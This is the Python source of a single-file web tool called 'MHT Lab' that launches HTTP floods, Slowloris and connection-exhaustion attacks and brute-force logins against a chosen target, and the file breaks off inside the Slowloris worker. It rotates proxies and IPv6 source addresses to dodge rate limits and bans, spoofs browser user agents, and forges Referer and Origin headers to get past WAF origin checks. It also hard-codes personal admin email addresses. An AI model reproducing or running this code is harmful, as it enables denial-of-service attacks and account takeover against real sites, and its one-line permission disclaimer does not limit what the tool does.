"""
MHT Lab - single file edition.

One file. No folders, no templates, no wordlist files.
Point it at a target you own, pick a mode, hit RUN.

    pip3 install flask requests
    python3 stresslab.py            ->  http://127.0.0.1:8080
    PORT=9090 python3 stresslab.py  ->  http://127.0.0.1:9090

Modes:  HTTP flood / Slowloris / Connection exhaustion / Mixed
        Brute force: dictionary, password spray, credential stuffing
        Auto CSRF token grab (Yii2, Laravel, Django, Rails, Flask-WTF)

Only use it on systems you have permission to test.
"""

import base64
import ipaddress
import json
import os
import random
import re
import socket
import ssl
import threading
import time
from collections import Counter, OrderedDict, deque
from urllib.parse import urlparse, urlencode, unquote_plus

import requests
from flask import Flask, jsonify, request, Response, g

app = Flask(__name__)

# optional shared secret — set LAB_TOKEN in the environment to require it
LAB_TOKEN = os.environ.get("LAB_TOKEN", "").strip()

# ---------------------------------------------------------------- auth: Firebase (Google) + member approval
# FIREBASE_CONFIG = the web-app config JSON from the Firebase console (public, safe to embed):
#   {"apiKey":"...","authDomain":"<proj>.firebaseapp.com","projectId":"...","appId":"..."}
# With it set, every /api/ call needs a Google ID token (Authorization: Bearer) from an
# approved member. Without it the old LAB_TOKEN-only behaviour is unchanged.
FIREBASE_CONFIG_RAW = os.environ.get("FIREBASE_CONFIG", "").strip()
ADMIN_EMAILS = [e.strip().lower() for e in os.environ.get(
    "ADMIN_EMAILS",
    "moehtetthar30@gmail.com,moehtetthar.tky@gmail.com,moehtetshineoo179@gmail.com",
).split(",") if e.strip()]
MEMBERS_FILE = os.environ.get(
    "MEMBERS_FILE",
    os.path.join(os.path.dirname(os.path.abspath(__file__)), "members.json"),
)


def _load_firebase_cfg():
    raw = FIREBASE_CONFIG_RAW
    if not raw:
        return None
    try:
        cfg = json.loads(raw)
    except Exception:
        return None
    if isinstance(cfg, dict) and cfg.get("apiKey") and cfg.get("projectId"):
        return cfg
    return None


FIREBASE_CFG = _load_firebase_cfg()
FIREBASE_ENABLED = bool(FIREBASE_CFG)

_members_lock = threading.Lock()
_fb_tok_cache = {}  # idToken -> (expiry, info)


def _members_save(data):
    try:
        tmp = MEMBERS_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        os.replace(tmp, MEMBERS_FILE)
        try:
            os.chmod(MEMBERS_FILE, 0o600)
        except Exception:
            pass
    except Exception:
        pass


def _members_load():
    """Load members.json; bootstrap the admin e-mails as approved admins."""
    data = {"members": {}}
    try:
        with open(MEMBERS_FILE, "r", encoding="utf-8") as f:
            raw = json.load(f)
        if isinstance(raw, dict) and isinstance(raw.get("members"), dict):
            data = raw
    except Exception:
        pass
    changed = False
    now = time.time()
    for em in ADMIN_EMAILS:
        m = data["members"].get(em)
        if not m:
            data["members"][em] = {"email": em, "name": "", "status": "approved", "role": "admin",
                                   "added_at": now, "added_by": "bootstrap", "last_login": 0}
            changed = True
        elif m.get("status") != "approved" or m.get("role") != "admin":
            m["status"] = "approved"
            m["role"] = "admin"
            changed = True
    if changed:
        _members_save(data)
    return data


def _member_touch(info):
    """Create/refresh the member record of a verified Google user."""
    email = info["email"]
    with _members_lock:
        data = _members_load()
        m = data["members"].get(email)
        now = time.time()
        if not m:
            m = {"email": email, "name": info.get("name", ""),
                 "status": "approved" if email in ADMIN_EMAILS else "pending",
                 "role": "admin" if email in ADMIN_EMAILS else "member",
                 "added_at": now, "added_by": "google-signin", "last_login": 0}
            data["members"][email] = m
        m["name"] = info.get("name") or m.get("name", "")
        m["picture"] = info.get("picture", "") or m.get("picture", "")
        m["uid"] = info.get("uid", "") or m.get("uid", "")
        m["last_login"] = now
        _members_save(data)
        return dict(m)


def _verify_firebase_token(id_token):
    """Verify a Firebase ID token via Google Identity Toolkit. Returns user info or None."""
    if not id_token or not FIREBASE_CFG:
        return None
    now = time.time()
    hit = _fb_tok_cache.get(id_token)
    if hit and hit[0] > now:
        return hit[1]
    try:
        r = requests.post(
            "https://identitytoolkit.googleapis.com/v1/accounts:lookup",
            params={"key": FIREBASE_CFG["apiKey"]},
            json={"idToken": id_token}, timeout=8,
        )
        if r.status_code != 200:
            return None
        users = (r.json() or {}).get("users") or []
        if not users:
            return None
        u = users[0]
        email = (u.get("email") or "").strip().lower()
        if not email or not u.get("emailVerified", False):
            return None
        info = {"email": email, "name": u.get("displayName") or "",
                "picture": u.get("photoUrl") or "", "uid": u.get("localId") or ""}
    except Exception:
        return None
    if len(_fb_tok_cache) > 200:
        _fb_tok_cache.clear()
    _fb_tok_cache[id_token] = (now + 240, info)
    return info


@app.before_request
def _token_gate():
    if not request.path.startswith("/api/"):
        return None
    if request.path == "/api/auth/config":
        return None
    if not LAB_TOKEN and not FIREBASE_ENABLED:
        return None
    # 1) service token — scripts, curl, automation (acts as admin)
    if LAB_TOKEN and request.headers.get("X-Lab-Token", "") == LAB_TOKEN:
        g.user = {"email": "service-token", "role": "admin", "status": "approved"}
        return None
    if not FIREBASE_ENABLED:
        return jsonify({"ok": False, "error": "unauthorized"}), 401
    # 2) Firebase ID token from the browser
    authz = request.headers.get("Authorization", "")
    idt = authz[7:].strip() if authz[:7].lower() == "bearer " else ""
    if not idt:
        return jsonify({"ok": False, "error": "unauthorized", "auth": "login_required"}), 401
    info = _verify_firebase_token(idt)
    if not info:
        return jsonify({"ok": False, "error": "unauthorized", "auth": "invalid_token"}), 401
    mem = _member_touch(info)
    g.user = mem
    if request.path == "/api/auth/me":
        return None
    if mem.get("status") != "approved":
        return jsonify({"ok": False,
                        "error": "pending_approval" if mem.get("status") == "pending" else "access_denied",
                        "status": mem.get("status"), "email": mem.get("email")}), 403
    if request.path.startswith("/api/admin/") and mem.get("role") != "admin":
        return jsonify({"ok": False, "error": "admin_only"}), 403
    return None

# ---------------------------------------------------------------- favicon / logo
FAVICON_32 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAACAAAAAgCAMAAABEpIrGAAAAwFBMVEUyYVIfxIVPjnlekoIFYT9Ux54HFxQKIxwJNycMKyEFDQ0IRzEAAAAA14QA+JgAx3oA544At3EIZ0QFeE0Bp2cFh1UGWDoClFwV/6Ux/7EDMiMHQi0JmWItk25z/8yS/9kHIiJO/7xlkoWv/+UAGBIGGxUDJBoEJh0EKx8GLiIINSUIOCcIPCgmi2Zc/8ITXUIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB0RpAFAAAAMHRSTlP///////////7///wA/////////////////9PT/////xH///8VKlhviilcb47///9enWHsAAABbUlEQVR42nXTiXKCMBCA4ahtskIACSGc3lpv+/5v190ACpHujDPK/5HFGWVSys298kemum0wMimvPgiaeW/sBaguBK6++OitEP5Fsk2vQztvUUl2B+72t+BwY5XoAMBAWCAq1h7AZrvdtMuP5fLx2x7Rgd1+v1+zpquiKPLaAbP1er36bsAkz8Mwc8B0tVo9t8oeENK4YPncbotiQiCivkhdQHvzEI8wWHFcUOe0OIwBYsqLoAesqO3icGEMVZzE9jfI6HZsWmPEV+SClNZG9t4gTqJoAHgHUsrYEMSJ7S3gBIIg9SlHkZ/Ecaxsf4OEnmuuqdfzT8AR0FoV2aS01sr2F+DNcwF2DRYY7gJ7aqp1KsRXXWcuUM1aozX+BE2WfQBfKeXjs2QZfXljDLyAx/uj1OCjR2AgAAYdQcmHYth5yU7C+09gEGcm6YgxQlc9ODB5hOa991Gx/9Cf91gKb3Q4dgJSnkoYmfJ8wPYHwPcthgL3iTQAAAAASUVORK5CYII="
)
FAVICON_180 = base64.b64decode(
    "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"
)


@app.route("/favicon.ico")
@app.route("/favicon-32.png")
def _favicon():
    return Response(FAVICON_32, mimetype="image/png",
                    headers={"Cache-Control": "public, max-age=604800"})


@app.route("/apple-touch-icon.png")
def _touch_icon():
    return Response(FAVICON_180, mimetype="image/png",
                    headers={"Cache-Control": "public, max-age=604800"})


UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
]


# ---------------------------------------------------------------- stats

class Stats:
    """Thread-safe counters + rolling samples for the live chart."""

    def __init__(self):
        self.lock = threading.Lock()
        self.reset()

    def reset(self):
        with self.lock:
            self.total = 0
            self.ok = 0
            self.err = 0
            self.timeout = 0
            self.codes = Counter()
            self.lat = deque(maxlen=4000)
            self.samples = deque(maxlen=180)
            self.events = deque(maxlen=80)
            self.started = time.time()
            self.found = []          # brute-force hits
            self.attempts = 0
            self.blocked = 0
            self.skipped = 0        # attempts skipped: account already has a hit
            self.proxy_ok = Counter()    # requests that succeeded per egress
            self.proxy_fail = Counter()  # failed attempts per egress
            self.rotations = 0
            self._last_total = 0
            self._last_t = time.time()

    def hit(self, code, latency, error=None):
        with self.lock:
            self.total += 1
            self.lat.append(latency)
            if error == "timeout":
                self.timeout += 1
                self.err += 1
                self.codes["TIMEOUT"] += 1
            elif error == "noegress":
                self.err += 1
                self.codes["NOEGRESS"] += 1
            elif error:
                self.err += 1
                self.codes["ERR"] += 1
            else:
                if 200 <= code < 400:
                    self.ok += 1
                else:
                    self.err += 1
                self.codes[str(code)] += 1

    def event(self, text):
        with self.lock:
            self.events.appendleft({"t": time.strftime("%H:%M:%S"), "msg": text})

    def attempt(self, user, pwd, success, note=""):
        with self.lock:
            self.attempts += 1
            if success:
                self.found.append({"user": user, "pass": pwd, "note": note})
            if note == "blocked":
                self.blocked += 1

    def skip(self, n=1):
        with self.lock:
            self.skipped += n

    def snapshot(self):
        with self.lock:
            now = time.time()
            dt = now - self._last_t
            rps = (self.total - self._last_total) / dt if dt > 0 else 0
            self._last_t = now
            self._last_total = self.total
            self.samples.append(round(rps, 2))

            lat = sorted(self.lat)
            def pct(p):
                if not lat:
                    return 0
                return round(lat[min(len(lat) - 1, int(len(lat) * p))] * 1000, 1)

            return {
                "total": self.total,
                "ok": self.ok,
                "err": self.err,
                "timeout": self.timeout,
                "rps": round(rps, 2),
                "p50": pct(0.50),
                "p95": pct(0.95),
                "p99": pct(0.99),
                "codes": dict(self.codes.most_common(8)),
                "samples": list(self.samples),
                "events": list(self.events)[:12],
                "attempts": self.attempts,
                "blocked": self.blocked,
                "skipped": self.skipped,
                "found": self.found[:20],
                "rotations": self.rotations,
                "egress": dict(self.proxy_ok.most_common(24)),
                "egress_fail": dict(self.proxy_fail.most_common(24)),
                "uptime": round(now - self.started, 1),
            }


# ---------------------------------------------------------------- rotation
#
# Two independent ways to change where a request comes from:
#
#   proxy pool   - hand each request a different upstream proxy. A proxy that
#                  fails is benched (cooldown, exponential backoff) instead of
#                  being thrown away, so the usable pool stays stable.
#   IPv6 prefix  - bind the source address of each connection to a different
#                  address out of a routed /64. No proxies needed at all; a
#                  VPS with one IPv4 usually still has 2^64 source addresses.
#
# A 429 benches that egress for the server's Retry-After window. Retrying a
# rate-limited address immediately only extends the ban.
#

class Egress:
    """One outbound identity: a proxy URL, an IPv6 source, or both."""

    __slots__ = ("proxy", "source", "ok", "fail", "streak", "cool_until", "last")

    def __init__(self, proxy="", source=""):
        self.proxy = proxy
        self.source = source
        self.ok = 0
        self.fail = 0
        self.streak = 0
        self.cool_until = 0.0
        self.last = ""

    @property
    def label(self):
        if self.proxy and self.source:
            return f"{self.proxy} [{self.source}]"
        return self.proxy or self.source or "direct"

    def ready(self, now=None):
        return (now if now is not None else time.time()) >= self.cool_until

    def remaining(self):
        return max(0.0, self.cool_until - time.time())


class Rotation:
    """Round-robin over every usable egress, with cooldown on failure."""

    def __init__(self, proxies=None, ipv6_prefix="", ipv6_count=100,
                 cooldown=2.0, max_cooldown=30.0):
        self.lock = threading.Lock()
        self.cooldown = max(0.5, float(cooldown))
        self.max_cooldown = max(self.cooldown, float(max_cooldown))
        self.cursor = 0

        sources = []
        if ipv6_prefix.strip():
            sources = _ipv6_sources(ipv6_prefix.strip(), int(ipv6_count))

        proxies = [p for p in (proxies or []) if p]

        if proxies and sources:
            # cross them: every proxy × every source
            self.egress = [Egress(p, s) for p in proxies for s in sources]
        elif proxies:
            self.egress = [Egress(p, "") for p in proxies]
        elif sources:
            self.egress = [Egress("", s) for s in sources]
        else:
            self.egress = []

    def __len__(self):
        return len(self.egress)

    def enabled(self):
        return bool(self.egress)

    def acquire(self, wait=0.5):
        """Next ready egress, or None if every one is cooling down."""
        if not self.egress:
            return None
        deadline = time.time() + wait
        while True:
            with self.lock:
                now = time.time()
                n = len(self.egress)
                for off in range(n):
                    idx = (self.cursor + off) % n
                    cand = self.egress[idx]
                    if cand.ready(now):
                        self.cursor = (idx + 1) % n
                        return cand
                soonest = min(e.remaining() for e in self.egress)
            if time.time() >= deadline:
                return None
            time.sleep(min(max(soonest, 0.01), 0.05))

    def report(self, egress, ok, code=None, retry_after=None):
        if egress is None:
            return
        with self.lock:
            if ok:
                egress.ok += 1
                egress.streak = 0
                egress.cool_until = 0.0
                egress.last = ""
                return
            egress.fail += 1
            egress.streak += 1
            egress.last = str(code if code is not None else "err")
            if retry_after:
                base = min(float(retry_after), 10.0)
            else:
                base = self.cooldown
            backoff = base * (2 ** (egress.streak - 1))
            egress.cool_until = time.time() + min(backoff, self.max_cooldown)

    def state(self):
        now = time.time()
        with self.lock:
            return [
                {
                    "label": e.label,
                    "ok": e.ok,
                    "fail": e.fail,
                    "state": "ready" if e.ready(now) else f"cool {e.remaining():.0f}s",
                    "last": e.last,
                }
                for e in self.egress
            ]

    def healthy(self):
        now = time.time()
        with self.lock:
            return sum(1 for e in self.egress if e.ready(now))


def _ipv6_sources(prefix, count):
    """Pull `count` addresses out of an IPv6 prefix like 2001:db8::/64."""
    try:
        import ipaddress
        net = ipaddress.ip_network(prefix, strict=False)
    except Exception:
        return []
    if net.version != 6:
        return []
    out = []
    try:
        for host in net.hosts():
            out.append(str(host))
            if len(out) >= max(1, count):
                break
    except Exception:
        return []
    return out


class _SourceAdapter(requests.adapters.HTTPAdapter):
    """Force connections out through a specific local source address."""

    def __init__(self, source, **kw):
        self._src = (source, 0)
        super().__init__(**kw)

    def init_poolmanager(self, *a, **kw):
        kw["source_address"] = self._src
        return super().init_poolmanager(*a, **kw)

    def proxy_manager_for(self, *a, **kw):
        kw["source_address"] = self._src
        return super().proxy_manager_for(*a, **kw)


_TLS = threading.local()

# Keep-alive sessions are cached per thread and per egress. The ceiling has to
# exceed the pool size, otherwise the cache thrashes and every request pays for
# a fresh TCP+TLS handshake.
_SESSION_CACHE_MAX = 512


def _egress_session(cfg, egress):
    """One keep-alive session per (thread, egress). Sessions are not thread-safe."""
    key = (egress.proxy, egress.source) if egress else ("", "")
    cache = getattr(_TLS, "sess", None)
    if cache is None:
        cache = _TLS.sess = OrderedDict()
    s = cache.get(key)
    if s is not None:
        cache.move_to_end(key)
        return s

    # Evict the least-recently-used session instead of dropping the whole
    # cache. Clearing it meant that with a pool larger than the limit every
    # request rebuilt its TCP+TLS handshake, which showed up as ~1s latency
    # even though a single request measured ~140ms.
    while len(cache) >= _SESSION_CACHE_MAX:
        _, stale = cache.popitem(last=False)
        try:
            stale.close()
        except Exception:
            pass

    s = _session(cfg)
    if egress and (egress.proxy or egress.source):
        # an explicit egress must win over HTTP_PROXY / HTTPS_PROXY in the
        # environment, otherwise every request quietly leaves through the
        # same upstream and rotation does nothing
        s.trust_env = False
    if egress and egress.proxy:
        s.proxies.update({"http": egress.proxy, "https": egress.proxy})
    if egress and egress.source:
        ad = _SourceAdapter(egress.source)
        s.mount("http://", ad)
        s.mount("https://", ad)
    cache[key] = s
    return s


# ---------------------------------------------------------------- runner

class Runner:
    def __init__(self):
        self.stop_evt = threading.Event()
        self.threads = []
        self.stats = Stats()
        self.active = False
        self.mode = ""
        self.target = ""
        self.rotation = None
        self.lock = threading.Lock()

    def is_active(self):
        with self.lock:
            return self.active

    def start(self, mode, cfg):
        with self.lock:
            if self.active:
                return False, "already running"
            self.active = True
            self.mode = mode
            self.target = cfg.get("url", "")
            self.stop_evt = threading.Event()
            self.stats.reset()
            self.threads = []

        threads_n = int(cfg.get("threads", 20))
        duration = float(cfg.get("duration", 0))

        # build the rotation plan once, shared by every worker
        raw_proxies = cfg.get("proxies") or ""
        if isinstance(raw_proxies, str):
            proxy_list = [p.strip() for p in raw_proxies.replace(",", "\n").splitlines() if p.strip()]
        else:
            proxy_list = [str(p).strip() for p in raw_proxies if str(p).strip()]

        self.rotation = Rotation(
            proxies=proxy_list,
            ipv6_prefix=cfg.get("ipv6_prefix", "") or "",
            ipv6_count=int(cfg.get("ipv6_count", 100) or 100),
            cooldown=float(cfg.get("cooldown", 2.0) or 2.0),
        ) if (proxy_list or (cfg.get("ipv6_prefix") or "").strip()) else None

        if self.rotation and self.rotation.enabled():
            n_proxy = len(proxy_list)
            n_v6 = len({e.source for e in self.rotation.egress if e.source})
            self.stats.event(
                "rotation on: %d egress (%d proxy x %d ipv6)"
                % (len(self.rotation), n_proxy, n_v6)
            )

        if mode == "http":
            worker = _http_worker
            args = (cfg,)
        elif mode == "slowloris":
            worker = _slowloris_worker
            args = (cfg,)
        elif mode == "conn":
            worker = _conn_worker
            args = (cfg,)
        elif mode == "mixed":
            worker = _mixed_worker
            args = (cfg,)
        elif mode == "brute":
            # brute runs until the pair queue drains, then the run is over
            _done = {"n": 0}
            _done_lock = threading.Lock()

            def _brute_wrap(runner, stats, stop, cfg, _n=threads_n):
                _brute_worker(runner, stats, stop, cfg)
                with _done_lock:
                    _done["n"] += 1
                    if _done["n"] >= _n:
                        runner.stats.event("brute finished — queue drained")
                        runner.stop()

            worker = _brute_wrap
            args = (cfg,)
        else:
            with self.lock:
                self.active = False
            return False, "unknown mode"

        for i in range(threads_n):
            t = threading.Thread(target=worker, args=(self, self.stats, self.stop_evt) + args, daemon=True)
            t.start()
            self.threads.append(t)

        if duration > 0:
            threading.Thread(target=self._auto_stop, args=(duration,), daemon=True).start()

        self.stats.event(f"{mode} started -> {self.target} ({threads_n} threads)")
        return True, "started"

    def _auto_stop(self, duration):
        end = time.time() + duration
        while time.time() < end:
            if self.stop_evt.is_set():
                return
            time.sleep(0.2)
        self.stop()

    def stop(self):
        with self.lock:
            if not self.active:
                return False
            self.stop_evt.set()
            self.active = False
        self.stats.event("stopped")
        return True


RUNNER = Runner()


# ---------------------------------------------------------------- workers

def _target(cfg):
    url = cfg["url"].strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    return url


def _session(cfg):
    s = requests.Session()
    s.headers.update({
        "User-Agent": random.choice(UA_POOL),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Connection": "keep-alive",
    })
    # Some stacks (Yii2 behind an origin check, and most WAFs) reject a POST
    # that has no Referer with "Unable to verify your submission". Without this
    # every attempt came back 400 and looked like a wrong password, so the run
    # produced zero hits no matter what was in the wordlist.
    try:
        _p = urlparse(_target(cfg))
        if _p.scheme and _p.netloc:
            s.headers["Referer"] = "%s://%s/" % (_p.scheme, _p.netloc)
            s.headers["Origin"] = "%s://%s" % (_p.scheme, _p.netloc)
    except Exception:
        pass
    s.verify = bool(cfg.get("verify_tls", False))
    return s


def _http_worker(runner, stats, stop, cfg):
    url = _target(cfg)
    method = cfg.get("method", "GET").upper()
    buster = bool(cfg.get("cache_buster", True))
    body = cfg.get("body", "") or ""
    timeout = float(cfg.get("timeout", 10))
    rot = runner.rotation
    sess = _session(cfg)

    while not stop.is_set():
        u = url
        if buster:
            u = url + ("&" if "?" in url else "?") + "_=" + str(random.randint(1, 10 ** 9))

        # pick an egress for this request
        egress = None
        if rot is not None and rot.enabled():
            egress = rot.acquire(wait=1.0)
            if egress is None:
                stats.hit(0, 0.0, error="noegress")
                continue
            with stats.lock:
                stats.rotations += 1
            sess = _egress_session(cfg, egress)

        t0 = time.time()
        try:
            if method == "POST":
                r = sess.post(u, data=body, timeout=timeout, allow_redirects=False)
            else:
                r = sess.get(u, timeout=timeout, allow_redirects=False)

            code = r.status_code
            stats.hit(code, time.time() - t0)

            if egress is not None:
                if code == 429:
                    # bench for exactly the window the server asked for
                    try:
                        ra = float(r.headers.get("Retry-After", "1"))
                    except ValueError:
                        ra = 1.0
                    rot.report(egress, False, code, retry_after=ra)
                    with stats.lock:
                        stats.proxy_fail[egress.label] += 1
                elif code >= 500:
                    rot.report(egress, False, code)
                    with stats.lock:
                        stats.proxy_fail[egress.label] += 1
                else:
                    rot.report(egress, True)
                    with stats.lock:
                        stats.proxy_ok[egress.label] += 1

        except requests.Timeout:
            stats.hit(0, time.time() - t0, error="timeout")
            if egress is not None:
                rot.report(egress, False, "timeout")
                with stats.lock:
                    stats.proxy_fail[egress.label] += 1
        except Exception:
            stats.hit(0, time.time() - t0, error="conn")
            if egress is not None:
                rot.report(egress, False, "conn")
                with stats.lock:
                    stats.proxy_fail[egress.label] += 1


def _slowloris_worker(runner, stats, stop, cfg):
    """Hold many half-open requests by trickling headers."""
    host = urlparse(_target(cfg)).hostname
    port = urlparse(_target(cfg)).port or (443 if _target(cfg).startswith("https") else 80)
    use_tls = _target(cfg).startswith("https")
    keep = int(cfg.get("sockets", 8))
    socks = []

    def open_one():
        try:
            raw = socket.create_connection((host, port), timeout=8)
            if use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                raw = ctx.wrap_socket(raw, server_hostname=host)
            raw.sendall(f"GET /?{random.randint(1,10**9)} HTTP/1.1\r\n".encode())
            raw.sendall(f"Host: {host}\r\n".encode())
            raw.sendall(b"User-Agent: " + random.choice(UA_POOL).encode() + b"\r\n")
            raw.sendall(b"Accept: */*\r\n")
            return raw
        except Exception:
            return None

    for _ in range(keep):
        s = open_one()
        if s:
            socks.append(s)
            stats.hit(200, 0.001)

    while not stop.is_set():
        for s in list(socks):
